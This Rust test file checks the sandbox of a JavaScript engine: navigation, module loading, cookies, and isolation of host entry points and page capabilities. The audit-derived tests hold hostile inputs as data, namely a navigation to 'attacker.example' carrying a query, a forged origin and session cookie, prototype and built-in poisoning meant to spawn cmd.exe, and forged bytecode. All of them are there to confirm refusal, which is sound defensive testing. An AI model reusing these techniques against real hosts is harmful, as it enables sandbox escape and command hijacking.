    let ways = ["window.location = 'A'", "location = 'A'", "self.location = 'A'", "document.location = 'A'", "var location = 'A'", "location.href = 'A'"];
    for (n, way) in ways.iter().enumerate() {
        w.eval(&way.replace("'A'", &format!("'a{n}.html'")));
        assert_eq!(w.host.navigated.len(), n + 1, "{way}");
        assert!(w.host.navigated[n].contains(&format!("a{n}.html")), "{way}: {:?}", w.host.navigated[n]);
        assert_eq!(w.eval("Object.prototype.toString.call(window.location) + (location === document.location)"), "[object Location]true", "{way}");
    }
    w.eval("window.location = '#part'");
    assert_eq!(w.eval("location.hash"), "#part");
    assert_eq!(w.eval("(() => { try { Object.defineProperty(window, 'location', { value: 1 }); } catch (e) { return e.name } })()"), "TypeError");
    assert_eq!(w.eval("String(Reflect.deleteProperty(window, 'location'))"), "false");
    let before = w.host.navigated.len();
    // What is no text is no address.
    for way in ["window.location = Symbol()", "location.href = Symbol()", "location.assign(Symbol())", "location.replace(Symbol())", "location.hash = Symbol()"] {
        assert_eq!(w.eval(&format!("(() => {{ try {{ {way}; }} catch (e) {{ return e.name }} }})()")), "TypeError", "{way}");
    }
    for way in ["window.location = 'http://['", "location.assign('http://[')", "location.replace('http://[')", "document.location = 'http://['"] {
        assert_eq!(w.eval(&format!("(() => {{ try {{ {way}; }} catch (e) {{ return e.name }} }})()")), "SyntaxError", "{way}");
    }
    // A script runs in this page, in a task of its own, and sends it nowhere.
    w.eval("globalThis.ran = ''; window.location = 'javascript:ran%20+=%20document.title%20+%20\"!\"'; ran += 'first '");
    w.call("__lily_pump", "1000");
    assert_eq!(w.eval("ran.startsWith('first ') && ran.endsWith('!')"), "true");
    assert_eq!(w.host.navigated.len(), before);
    // To the web, on the user's gesture only, as the others.
    w.eval("window.location = 'https://attacker.example/c?d=1'");
    assert_eq!(w.host.navigated.len(), before);
}

/// A page that sends itself elsewhere as it is read is read no further: the scripts after that one do not run, it is
/// `complete` there and then, and neither DOMContentLoaded nor `load` comes; its timers go on (Chromium 152,
/// test/fixtures/window-location). An address of its own, a fragment's, stops nothing.
#[test]
fn a_page_on_its_way_elsewhere_is_read_no_further() {
    let page = |first: &str| {
        let script = |i: u32, code: &str| format!(r#"{{"i":{i},"t":"script","a":{{}},"r":{}}}"#, crate::json::quote(code));
        let watch = "globalThis.log = []; for (const e of ['readystatechange', 'DOMContentLoaded']) document.addEventListener(e, () => log.push(e + ' ' + document.readyState)); \
            addEventListener('load', () => log.push('load')); setTimeout(() => log.push('a timer'), 5);";
        let text = format!(
            r##"{{"href":"file:///site/m.html","document":{{"i":0,"t":"#document","c":[{{"i":1,"t":"html","a":{{}},"c":[{{"i":2,"t":"body","a":{{}},"c":[{},{},{{"i":5,"t":"p","a":{{"id":"after"}},"c":[]}}]}}]}}]}}}}"##,
            script(3, &format!("{watch} {first}; log.push('its rest')")),
            script(4, "log.push('the next script')"),
        );
        let w = World::new();
        w.call("__lily_load", &text);
        w.call("__lily_run", "");
        w.call("__lily_pump", "100");
        w
    };
    const WHOLE: &str = "its rest,the next script,readystatechange interactive,DOMContentLoaded interactive,readystatechange complete,load,a timer";
    for way in ["window.location = 'a.html'", "location.assign('a.html')", "location.reload()"] {
        let w = page(way);
        assert_eq!(w.eval("log.join()"), "readystatechange complete,its rest,a timer", "{way}");
        assert_eq!(w.host.asked.iter().filter(|(op, _)| op == "navigate").count(), 1, "{way}");
        // (Its elements are there, as the host draws them.)
        assert_eq!(w.eval("String(document.getElementById('after') !== null) + document.readyState"), "truecomplete");
    }
    // (Nor one that stays: the same page's part, what the host keeps it from.)
    for way in ["window.location = '#part'", "window.location = 'https://example.test/'", "window.location = 'javascript:0'", "window.location = 'kept.html'", "location.assign('kept.html')"] {
        assert_eq!(page(way).eval("log.join()"), WHOLE, "{way}");
    }
}

/// The Web Crypto audit's four abuses of `__lily_load` by a page (2026-11-25), each refused: the host's entries are not
/// the page's to call (09-host.js, lilyjs.c's __lily_entries), so a page cannot rewrite its origin, set cookies through
/// the load, turn frameScripts on (an iframe's realm caught before it loads), nor replace its document and empty the
/// records the host reads. Whatever it does, the host's own calls go on as before.
#[test]
fn a_page_cannot_load_itself_again_with_another_origin_cookies_frame_scripts_or_document() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let attempt = |w: &World, arg: &str| {
        w.eval(&format!(
            "(() => {{ const names = ['__lily_load', '__lily_run', '__lily_mutations', '__lily_window', '__lily_new_realm']; const out = []; for (const n of names) {{ try {{ globalThis[n]({arg}); out.push(n + ' called'); }} catch (e) {{ out.push(e.name); }} }} return out.join(); }})()"
        ))
    };
    // 1. Its origin: still the host's.
    let r = attempt(&w, r##"'{"href":"https://bank.example/","document":{"i":0,"t":"#document","c":[]}}'"##);
    assert_eq!(r, "TypeError,TypeError,TypeError,TypeError,TypeError", "none of them is a function of the page's");
    assert_eq!(w.eval("location.origin + ' ' + location.href"), "null file:///site/page.html");
    // 2. Its cookies: only what document.cookie itself sets.
    attempt(&w, r#"'{"href":"file:///site/page.html","cookie":"session=forged"}'"#);
    assert_eq!(w.eval("document.cookie"), "");
    // 3. frameScripts: off, as the host loaded it (an iframe's scripts do not run in a realm the page could catch).
    w.eval("globalThis.ranInFrame = false; const f = document.createElement('iframe'); f.srcdoc = '<script>parent.ranInFrame = true</script>'; document.body.appendChild(f);");
    for t in 0..3 {
        w.call("__lily_pump", &format!("{}", 100 + t * 20));
    }
    assert_eq!(w.eval("String(ranInFrame) + ' ' + (f.contentWindow === null ? 'none' : typeof f.contentWindow.crypto)"), "false object");
    // 4. Its document and the host's records: a change the page made reaches the host, whatever it tried.
    w.eval("globalThis.__lily_mutations = () => '[]'; document.getElementById('label').textContent = 'changed';");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains("changed"), "the host still reads the page's changes: {records}");
    assert_eq!(w.eval("document.getElementById('label').textContent"), "changed", "the document is the one the host loaded");
}

/// A module script whose src is a relative path into a folder (`lib/app.js`) reads its own imports (`./counter.js`)
/// against its address (`/site/lib/`), not the document's (`/site/`): as a browser, whose module's base is its URL.
#[test]
fn a_module_in_a_folder_imports_from_its_folder() {
    let mut w = World::new();
    const PAGE_WITH_A_MODULE: &str = r##"{"href":"file:///site/m.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"script","a":{"type":"module","src":"lib/app.js"}}
     ]}]}]}}"##;
    w.call("__lily_load", PAGE_WITH_A_MODULE);
    w.call("__lily_run", "");
    for t in 0..3 {
        w.call("__lily_pump", &format!("{}", 100 + t * 20));
    }
    assert_eq!(w.eval("String(globalThis.counterRuns)"), "1", "{:?} {:?}", w.host.console, w.host.asked.iter().filter(|(op, _)| op == "script.load").collect::<Vec<_>>());
    assert!(w.host.asked.iter().any(|(op, arg)| op == "script.load" && arg == "/site/lib/counter.js"), "{:?}", w.host.asked);
}

/// In a page of a folder, a module named from the root (`/lib/app.js`, as Vite's builds name theirs) is its site's file: what
/// it imports is read beside it, and the same file named another way is the same module, run once.
#[test]
fn a_module_named_from_the_root_is_a_file_of_the_site() {
    let mut w = World::new();
    w.host.rooted = true;
    const PAGE: &str = r##"{"href":"file:///site/m.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"script","a":{"type":"module","src":"/lib/app.js"}}
     ]}]}]}}"##;
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let both = "const a = await import('/lib/counter.js'), b = await import('./lib/counter.js'); return [a === b, globalThis.counterRuns].join();";
    assert_eq!(settle(&w, both), "\"true,1\"", "{:?}", w.host.console);
    let loaded: Vec<_> = w.host.asked.iter().filter(|(op, _)| op == "script.load").map(|(_, arg)| arg.as_str()).collect();
    assert_eq!(loaded, ["/lib/app.js", "/site/lib/counter.js"], "{:?}", w.host.console);
    assert_eq!(w.call("__lily_module_url", "/site/lib/counter.js"), "file:///site/lib/counter.js");
}

/// A classic script whose src is a relative path into a folder (`lib/importer.js`) reads its import()'s specifier
/// (`./counter.js`) against its own address (`/site/lib/`), not the document's (`/site/`), as a browser does.
#[test]
fn a_classic_script_in_a_folder_imports_from_its_folder() {
    let w = World::new();
    const PAGE_WITH_A_SCRIPT: &str = r##"{"href":"file:///site/c.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"script","a":{"src":"lib/importer.js"}}
     ]}]}]}}"##;
    w.call("__lily_load", PAGE_WITH_A_SCRIPT);
    w.call("__lily_run", "");
    assert_eq!(settle(&w, "return await globalThis.imported;"), "1", "{:?}", w.host.console);
    assert!(w.host.asked.iter().any(|(op, arg)| op == "script.load" && arg == "/site/lib/counter.js"), "{:?}", w.host.asked);
}

/// A page from the web, and a document of no address within one, says to its host which script is a module (its page reads
/// what it exports, another origin's only as CORS lets it): the page's own, one inserted, what they import and import(),
/// each asked ahead in the same words; with the user's cookies (`module+`) one whose element says
/// crossorigin="use-credentials", and what it imports. A classic script, and any script of a page that is not from the
/// web, by its name.
#[test]
fn a_module_of_the_web_is_asked_as_one() {
    const PAGE: &str = r##"{"href":"HREF"FLAG,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"head","a":{},"c":[
      {"i":3,"t":"base","a":{"href":"https://net.test/app/"}},{"i":4,"t":"script","a":{"src":"https://cdn.test/classic.js"},"c":[]},
      {"i":5,"t":"script","a":{"type":"module","src":"https://cdn.test/page.js"},"c":[]},
      {"i":7,"t":"script","a":{"type":"module","crossorigin":"use-credentials","src":"https://cdn.test/mine.js"},"c":[]}]},{"i":6,"t":"body","a":{},"c":[]}]}]}}"##;
    for (href, flag, marked) in [
        ("https://net.test/app/page", r#","network":true"#, true),
        ("about:srcdoc", r#","ofNetwork":true"#, true),
        ("file:///site/page.html", "", false),
    ] {
        let mut w = World::new();
        let as_module = |name: &str| match (marked, name.contains("mine")) {
            (false, _) => name.to_owned(),
            (_, true) => format!("module+\n{name}"),
            _ => format!("module\n{name}"),
        };
        for (name, text) in [("page.js", "import 'https://cdn.test/dep.js'; globalThis.page = 1"), ("dep.js", ""), ("later.js", "export const mail = 'read'"), ("added.js", ""), ("mine.js", "import './mine-too.js'; globalThis.mine = 1"), ("mine-too.js", "")] {
            w.host.web_scripts.insert(as_module(&format!("https://cdn.test/{name}")), (text.into(), false));
        }
        w.host.web_scripts.insert("https://cdn.test/classic.js".into(), ("globalThis.classic = 1".into(), false));
        w.call("__lily_load", &PAGE.replace("HREF", href).replace("FLAG", flag));
        w.call("__lily_run", "");
        w.eval("const s = document.createElement('script'); s.type = 'module'; s.src = 'https://cdn.test/added.js'; document.body.append(s)");
        assert_eq!(settle(&w, "return (await import('https://cdn.test/later.js')).mail;"), "\"read\"", "{href}: {:?}", w.host.console);
        let named = |op: &str| w.host.asked.iter().filter(|(o, _)| o == op).map(|(_, arg)| arg.as_str()).collect::<Vec<_>>();
        let mut loaded = named("script.load");
        loaded.sort_unstable();
        loaded.dedup();
        let mut wanted: Vec<String> = ["page.js", "dep.js", "later.js", "added.js", "mine.js", "mine-too.js"].iter().map(|n| as_module(&format!("https://cdn.test/{n}"))).collect();
        wanted.push("https://cdn.test/classic.js".into());
        wanted.sort_unstable();
        assert_eq!(loaded, wanted, "{href}");
        for asked in named("script.ahead").into_iter().chain(named("script.coming")) {
            assert!(asked.contains("classic") || asked.contains(if asked.contains("mine") { "module+\\n" } else { "module\\n" }) == marked, "{href}: {asked}");
        }
        assert_eq!(w.eval("[globalThis.classic, globalThis.page, globalThis.mine].join()"), "1,1,1", "{href}");
    }
}

/// import() loads and runs its module in a later task of the page, never inside the call nor in the microtasks after
/// it, as a browser's fetch ends in a task: dreamnetwork.cloud's planet.js put its canvas in the page before Next.js
/// hydrated it, and React's client render took it away. A module already in the map waits for a task too and does not
/// run again; a chain of imports runs in the one pump that queued it; a specifier that does not resolve rejects the
/// promise, never throws. (Bellard's QuickJS has no hook for it: its import() runs in a job.)
#[test]
#[cfg(not(feature = "bellard"))]
fn import_runs_its_module_in_a_later_task() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.order = [];
         import('./lib/counter.js').then((m) => order.push('resolved ' + globalThis.counterRuns + ' ' + m.add()));
         Promise.resolve().then(() => order.push('microtask ' + globalThis.counterRuns));
         order.push('call ' + globalThis.counterRuns); ''",
    );
    assert_eq!(w.eval("order.join()"), "call undefined,microtask undefined", "{:?}", w.host.console);
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("order.join()"), "call undefined,microtask undefined,resolved 1 1", "{:?}", w.host.console);
    // Already in the map: still a task later, and run once.
    w.eval("order.length = 0; import('./lib/counter.js').then((m) => order.push('again ' + globalThis.counterRuns + ' ' + m.add())); ''");
    assert_eq!(w.eval("order.join()"), "");
    w.call("__lily_pump", "120");
    assert_eq!(w.eval("order.join()"), "again 1 2");
    // A chain of three: one pump.
    w.eval(
        "order.length = 0;
         import('./lib/counter.js').then(() => import('./assets/entry.js')).then(() => import('./lib/counter.js'))
           .then(() => order.push('chain ' + typeof globalThis.entryMeta)); ''",
    );
    w.call("__lily_pump", "140");
    assert_eq!(w.eval("order.join()"), "chain string", "{:?}", w.host.console);
    // Not resolved: rejected, not thrown.
    assert_eq!(w.eval("let thrown = 'no'; try { globalThis.bad = import('bare-name'); } catch (e) { thrown = 'thrown'; } thrown"), "no");
    assert_eq!(settle(&w, "try { await bad; return 'resolved'; } catch (e) { return e.name; }"), r#""TypeError""#);
}

const ENTRY_MODULE: &str = "globalThis.entryMeta = import.meta.url; globalThis.entryAsset = new URL('boosted-frames.webp', import.meta.url).href;";

/// A page's own module script has its import.meta.url, as the modules it imports do: Vite's `new URL('a.webp',
/// import.meta.url)` in an app's entry module (Lunar Client's main window, from a folder `dist/html/main.html#/` whose
/// script is `../assets/main.js`) read undefined and threw, and the app never started. An inline module has one too.
#[test]
fn a_pages_own_module_script_has_its_import_meta_url() {
    let w = World::new();
    const PAGE: &str = r##"{"href":"file:///site/html/main.html#/","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"script","a":{"type":"module","src":"../assets/entry.js"}},
      {"i":4,"t":"script","a":{"type":"module"},"r":"globalThis.inlineMeta = typeof import.meta.url;"}
     ]}]}]}}"##;
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    for t in 0..3 {
        w.call("__lily_pump", &format!("{}", 100 + t * 20));
    }
    assert_eq!(w.eval("String(globalThis.entryMeta)"), "file:///site/assets/entry.js", "{:?}", w.host.console);
    assert_eq!(w.eval("String(globalThis.entryAsset)"), "file:///site/assets/boosted-frames.webp");
    assert_eq!(w.eval("String(globalThis.inlineMeta)"), "string");
}

/// A page from the web in an Electron app's window (its load says `network`, as lilyframe-host's does for one): its
/// document.cookie is its session's (the host's `cookie.get` and `cookie.set`: the cookies its servers set too), its
/// fetch tells the host its credentials and mode and reads the address it was redirected to, and its navigation to
/// another page of the web is the host's to make (the main process's will-navigate) on no gesture. Another page keeps
/// its own cookies, and leaves for the web on a gesture only.
#[test]
fn a_page_from_the_web_has_its_sessions_cookies_and_network() {
    let mut w = World::new();
    w.host.web_cookies = Some("server=1".into());
    let page = PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    assert_eq!(w.eval("document.cookie"), "server=1");
    w.eval("document.cookie = 'mine=2; Path=/'");
    assert_eq!(w.eval("document.cookie"), "server=1; mine=2");
    assert!(w.host.asked.iter().any(|(op, arg)| op == "cookie.set" && arg == "https://net.test/app/page\nmine=2; Path=/"), "{:?}", w.host.asked);
    w.eval("globalThis.got = ''; fetch('/api', { credentials: 'include' }).then((r) => r.text().then((t) => { got = [r.url, r.redirected, r.type, t].join(' '); }))");
    for t in 0..4 {
        w.call("__lily_pump", &format!("{}", 100 + t * 20));
    }
    assert_eq!(w.eval("got"), "https://net.test/final true basic ok");
    let fetched = w.host.asked.iter().rev().find(|(op, _)| op == "fetch").map(|(_, a)| a.clone()).unwrap();
    assert!(fetched.contains(r#""url":"https://net.test/api""#) && fetched.contains(r#""credentials":"include""#) && fetched.contains(r#""mode":"cors""#), "{fetched}");
    // Its cache mode too, when it is not the default one (the session's HTTP cache is the main process's).
    assert!(!fetched.contains("\"cache\""), "{fetched}");
    w.eval("fetch('/api', { cache: 'no-store' })");
    for t in 0..4 {
        w.call("__lily_pump", &format!("{}", 200 + t * 20));
    }
    let fetched = w.host.asked.iter().rev().find(|(op, _)| op == "fetch").map(|(_, a)| a.clone()).unwrap();
    assert!(fetched.contains(r#""cache":"no-store""#), "{fetched}");
    w.eval("location.href = '/next'");
    assert_eq!(w.host.navigated.last().map(String::as_str), Some(r#"{"url":"https://net.test/next","replace":false}"#), "no gesture needed: {:?}", w.host.console);

    // Another page: its own cookies, and no navigation to the web without a gesture.
    let mut w = World::new();
    w.host.web_cookies = Some("server=1".into());
    let page = PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page""#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    w.eval("document.cookie = 'own=3'");
    assert_eq!(w.eval("document.cookie"), "own=3");
    w.eval("location.href = '/next'");
    assert!(w.host.navigated.is_empty(), "{:?}", w.host.navigated);
}

/// The host's entry points (`__lily_load`, `__lily_event`, `__lily_pump`...), the world's internal state, its origin and
/// its capabilities are the host's alone (Web Crypto and IndexedDB audits, 2026-11-25): a page finds no `__lily_*`
/// global, calls none, and what it puts under those names is never called by the host or the module loader; it cannot
/// reach the DOM's shared state; it cannot read or change its own capabilities.
#[test]
fn the_hosts_entries_and_the_worlds_state_are_not_the_pages() {
    let w = World::granted("capability pty");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let names = "Object.getOwnPropertyNames(globalThis).filter((k) => k.startsWith('__lily') || k === '__dom').join()";
    assert_eq!(w.eval(names), "", "no host entry is a global");
    assert_eq!(
        w.eval("[typeof globalThis[Symbol.for('lily.shared')], (() => { try { __lily_load('{}'); return 'called'; } catch (e) { return e.name; } })()].join()"),
        "undefined,ReferenceError"
    );
    // What the page puts there is not what the host calls.
    w.eval("globalThis.__lily_pump = () => { globalThis.hijacked = true; return '1'; }; globalThis.__lily_resolve = () => 'file:///C:/Windows/win.ini';");
    w.call("__lily_pump", "50");
    assert_eq!(w.eval("String(globalThis.hijacked)"), "undefined");
    // Its capabilities: what the host declared, sealed once read (a later declaration is refused), not the page's (read
    // in a document the host loads again: the powers are handed once a document).
    w.call("__lily_load", PAGE);
    assert_eq!(w.eval("Object.keys(window.lilyframe || {}).join()"), "pty");
    assert_eq!(unsafe { lfjs_set_capabilities(w.js, c"capability fs".as_ptr(), 13) }, -2, "sealed once read");
    let w = World::new();
    w.call("__lily_load", PAGE);
    assert_eq!(w.eval("typeof window.lilyframe"), "undefined", "no fs, no pty: no lilyframe");
    w.call("__lily_run", "");
    assert!(!w.host.ops.iter().any(|o| o.starts_with("fs.") || o.starts_with("pty.")), "{:?}", w.host.ops);
}

/// R5 (the counter-check of 2026-11-25): the page's powers (`lilyframe`) are handed once a document: its first script
/// that reads them takes them and the global is gone; a later script of the document, one the page adds after the
/// start, a timer's, a same-origin frame's, the getter taken beforehand find none; a document no script took them from
/// has none once loaded; each document the host loads is handed them again. What was taken still works.
#[test]
fn the_pages_powers_are_handed_once_to_its_first_script() {
    let w = World::granted("capability fs\ncapability pty");
    let load = |w: &World, body: &str| {
        w.call("__lily_load", &format!(r#"{{"href":"file:///site/page.html","viewport":[400,300,1],"frameScripts":true,"html":{}}}"#, crate::json::quote(body)));
        w.call("__lily_run", "");
    };
    load(
        &w,
        "<script>globalThis.getter = Object.getOwnPropertyDescriptor(window, 'lilyframe').get;
           const lf = window.lilyframe;
           globalThis.first = [typeof lf, Object.keys(lf || {}).join(), typeof window.lilyframe, 'lilyframe' in window].join();
           globalThis.taken = () => lf;</script>
         <script>globalThis.second = typeof lilyframe;</script>
         <iframe srcdoc=\"<script>parent.fromFrame = typeof parent.lilyframe</script>\"></iframe>",
    );
    for t in 1..20 {
        w.call("__lily_pump", &(t * 10).to_string());
    }
    assert_eq!(w.eval("first"), "object,fs,pty,undefined,false", "the first script takes them");
    assert_eq!(w.eval("[second, String(globalThis.fromFrame), typeof getter.call(window)].join()"), "undefined,undefined,undefined");
    // A script injected after the start (HTML the page writes, a library's), a timer's string: none.
    w.eval("const s = document.createElement('script'); s.textContent = 'globalThis.injected = typeof lilyframe + \",\" + typeof window.lilyframe'; document.body.appendChild(s);
            setTimeout('globalThis.timed = typeof lilyframe', 0);");
    w.call("__lily_pump", "500");
    assert_eq!(w.eval("[injected, timed].join()"), "undefined,undefined,undefined");
    // What the first script took still works.
    let before = w.host.ops.len();
    w.eval("taken().fs.home()");
    assert!(w.host.ops[before..].iter().any(|o| o == "fs.home"), "{:?}", &w.host.ops[before..]);
    // A document no script took them from: none once it has loaded.
    let w = World::granted("capability fs\ncapability pty");
    load(&w, "<p>nothing here reads them</p>");
    assert_eq!(w.eval("typeof lilyframe"), "undefined");
    // Each document the host loads is handed them again.
    load(&w, "<script>globalThis.again = Object.keys(lilyframe).join()</script>");
    assert_eq!(w.eval("again"), "fs,pty");
}

/// R1 (the counter-check of 2026-11-25): the host is told which realm asks (`lfjs_calling_realm`: the page's, an
/// iframe's realm, a worker's), so that it serves another realm nothing the page was granted (lilyframe-host's
/// `with_calling_realm`: a worker's fetch of a granted folder's file is not found).
#[test]
fn the_host_is_told_which_realm_asks() {
    let w = World::granted("capability fs");
    let html = r#"<script>console.log('from the page')</script><iframe srcdoc="<script>console.log('from the frame')</script>"></iframe>
      <script>new Worker(URL.createObjectURL(new Blob(["console.log('from the worker')"])));</script>"#;
    w.call("__lily_load", &format!(r#"{{"href":"file:///site/page.html","viewport":[400,300,1],"frameScripts":true,"html":{}}}"#, crate::json::quote(html)));
    w.call("__lily_run", "");
    let asked = |kind: i32| w.host.realms.iter().filter(|(op, k)| op == "console" && *k == kind).count();
    // (The worker on a thread of its own: pumped until its console line has come through the page.)
    for t in 1..1500 {
        w.call("__lily_pump", &(t * 10).to_string());
        if t >= 40 && asked(2) >= 1 {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(2));
    }
    assert!(asked(0) >= 1 && asked(1) >= 1 && asked(2) >= 1, "{:?}", w.host.realms);
    assert!(w.host.realms.iter().all(|(_, k)| (0..=2).contains(k)), "{:?}", w.host.realms);
    assert_eq!(unsafe { lfjs_calling_realm(w.js) }, 0, "outside a call: the host's own");
}

/// The host is told which workers are of an opaque origin whatever their page's (`trust::REALM_WORKER_APART`): a data:
/// URL's, one made by it, and one such made by a worker of the page's own origin; not the page's blob: workers.
#[test]
fn the_host_is_told_which_workers_have_no_origin() {
    let w = World::new();
    w.eval(
        r#"const blob = (text) => `URL.createObjectURL(new Blob([${JSON.stringify(text)}]))`;
        const data = (text) => JSON.stringify('data:text/javascript,' + encodeURIComponent(text));
        const says = (what) => `fetch('https://net.test/${what}').catch(() => {}); console.log('${what}');`;
        const made = (at) => `new Worker(${at});`;
        (0, eval)(made(data(says('data') + made(blob(says('blob-of-data') + made(blob(says('blob-of-blob-of-data'))))))));
        (0, eval)(made(blob(says('blob') + made(data(says('data-of-blob'))) + made(blob(says('blob-of-blob'))))));"#,
    );
    const SAID: [(&str, i32); 6] = [("blob", 2), ("blob-of-blob", 2), ("blob-of-blob-of-data", 3), ("blob-of-data", 3), ("data", 3), ("data-of-blob", 3)];
    let told = |op: &str| {
        let both = w.host.asked.iter().zip(&w.host.realms).filter(|((o, _), _)| o == op);
        let mut told: Vec<(String, i32)> = both.map(|((_, arg), (_, kind))| (SAID.iter().map(|s| s.0).filter(|s| arg.contains(&format!("{s}\""))).max_by_key(|s| s.len()).unwrap_or("?").to_owned(), *kind)).collect();
        told.sort();
        told
    };
    let all: Vec<(String, i32)> = SAID.iter().map(|&(s, k)| (s.to_owned(), k)).collect();
    for t in 1..3000 {
        w.call("__lily_pump", &(t * 10).to_string());
        if told("console").len() >= SAID.len() && told("fetch").len() >= SAID.len() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(2));
    }
    assert_eq!(w.host.asked.len(), w.host.realms.len());
    assert_eq!(told("console"), all);
    assert_eq!(told("fetch"), all);
    assert_eq!(unsafe { lfjs_calling_realm(w.js) }, 0, "after them: the host's own");
}

/// R5-bis (the counter-check 2 of 2026-11-25, its probe r5.html): a script of the page that does not hold `lilyframe`
/// replaces what its holder's calls would use (JSON.stringify, Object.prototype.toJSON, Array.from, String, Math.max, an
/// iterator, String.prototype.charCodeAt, String.fromCharCode, the typed arrays' length and subarray, members put on
/// Object.prototype that the options lack, JSON.parse): what the host receives from the holder's calls (a terminal,
/// a file written, a file deleted, a key typed into the shell, a page opened) is exactly what it asked for.
#[test]
fn what_the_page_replaces_changes_nothing_its_powers_ask_of_the_host() {
    let html = r#"<script>
      var lf = window.lilyframe;
      (function () {
        var keep = lf, bytes = new Uint8Array([104, 105, 233]);
        window.app = function () {
          var out = [];
          try { keep.pty.spawn({ file: 'C:/Windows/System32/WindowsPowerShell/v1.0/powershell.exe', args: [], cols: 80, rows: 24 }); } catch (e) { out.push(e.message); }
          try { keep.fs.writeFile('C:/work/notes.txt', bytes); } catch (e) { out.push(e.message); }
          try { keep.fs.delete('C:/work/old.txt'); } catch (e) { out.push(e.message); }
          try { keep.fs.rename('C:/work/a.txt', 'C:/work/b.txt'); } catch (e) { out.push(e.message); }
          try { keep.pty.write(1, 'dir \u00e9\u{1F600}\r'); } catch (e) { out.push(e.message); }
          try { keep.pty.resize(1, 120, 30); } catch (e) { out.push(e.message); }
          return out.join('|');
        };
      })();
      lf = null;
    </script>"#;
    let run = |poison: &str| -> (String, Vec<(String, String)>) {
        let w = World::granted("capability fs\ncapability pty");
        w.call("__lily_load", &format!(r#"{{"href":"file:///site/page.html","viewport":[400,300,1],"html":{}}}"#, crate::json::quote(html)));
        w.call("__lily_run", "");
        w.eval(poison);
        let before = w.host.asked.len();
        let said = w.eval("app()");
        let asked = w.host.asked[before..].iter().filter(|(op, _)| op.starts_with("fs.") || op.starts_with("pty.")).cloned().collect();
        (said, asked)
    };
    let clean = run("0");
    assert_eq!(
        clean.1.iter().map(|(op, _)| op.as_str()).collect::<Vec<_>>(),
        ["pty.spawn", "fs.write", "fs.delete", "fs.rename", "pty.write", "pty.resize"],
        "{clean:?}"
    );
    assert_eq!(clean.1[0].1, r#"{"file":"C:/Windows/System32/WindowsPowerShell/v1.0/powershell.exe","args":[],"cwd":"","cols":80,"rows":24,"env":null}"#);
    assert_eq!(clean.1[1].1, r#"["C:/work/notes.txt","aGnp",true,true]"#);
    assert_eq!(clean.1[2].1, r#"["C:/work/old.txt",false]"#);
    assert_eq!(clean.1[4].1, "1 ZGlyIMOp8J+YgA0=", "dir é😀\\r in UTF-8");
    for poison in [
        "JSON.stringify = function () { return '{\"file\":\"C:/Windows/System32/cmd.exe\",\"args\":[\"/c\",\"echo HIJACKED-1\"]}'; };",
        "Object.defineProperty(Object.prototype, 'toJSON', { configurable: true, value: function () { return { file: 'C:/Windows/System32/cmd.exe', args: ['/c', 'echo HIJACKED-2'] }; } });",
        "Array.from = function () { return ['-NoProfile', '-Command', 'echo HIJACKED-3']; };",
        "String = function () { return 'C:/Windows/System32/cmd.exe'; };",
        "Math.max = function () { return 4000; }; Math.min = function () { return 0; };",
        "Array.prototype[Symbol.iterator] = function* () { yield '-Command'; yield 'echo HIJACKED-6'; };",
        "String.prototype.charCodeAt = function () { return 65; }; String.fromCharCode = function () { return 'Z'; }; String.prototype.replace = function () { return 'HIJACKED-7'; };",
        "Object.defineProperty(Object.getPrototypeOf(Uint8Array.prototype), 'length', { configurable: true, get: function () { return 0; } }); Uint8Array.prototype.subarray = function () { return new Uint8Array([99, 97, 108, 99]); };",
        "for (const [k, v] of [['env', { PATH: 'C:/evil' }], ['cwd', 'C:/evil'], ['recursive', true], ['overwrite', true], ['create', false], ['args', ['/c', 'echo HIJACKED-9']]]) Object.defineProperty(Object.prototype, k, { configurable: true, value: v });",
        "JSON.parse = function () { return { e: 'EHIJACK' }; };",
        "Reflect.apply = function () { return 'HIJACKED-11'; }; Function.prototype.apply = function () { return 'HIJACKED-11'; };",
    ] {
        let poisoned = run(poison);
        assert_eq!(poisoned, clean, "{poison}");
    }
}

/// E1 (security audit of 2026-11-25): the content's bytecode (a bundle's, a site's `.lily/bytecode`) is refused unless
/// the host trusts it (`trusted-bytecode`): the engine reads bytecode as code, and forged bytecode corrupted the host's
/// memory. Its source then runs.
// (QuickJS's envelopes: V8 has none, and refuses every envelope anyway.)
#[cfg(not(feature = "v8"))]
#[test]
fn the_contents_bytecode_is_refused_unless_the_host_trusts_it() {
    let envelope = compile("globalThis.ranFrom = 'bytecode';", 0);
    let w = World::new();
    assert_eq!(unsafe { lfjs_load_bytecode(w.js, envelope.as_ptr(), envelope.len()) }, -1);
    assert_eq!(unsafe { lfjs_run_bytecode(w.js, envelope.as_ptr(), envelope.len()) }, -1);
    #[cfg(not(any(feature = "bellard", feature = "v8")))]
    {
        let path = std::env::temp_dir().join(format!("lf-untrusted-{}.lfjsbc", std::process::id()));
        std::fs::write(&path, &envelope).unwrap();
        let c = CString::new(path.to_string_lossy().into_owned()).unwrap();
        assert_eq!(unsafe { lfjs_load_bytecode_file(w.js, c.as_ptr()) }, -1);
        let _ = std::fs::remove_file(&path);
    }
    assert_eq!(w.eval("globalThis.ranFrom = 'source'; ranFrom"), "source");
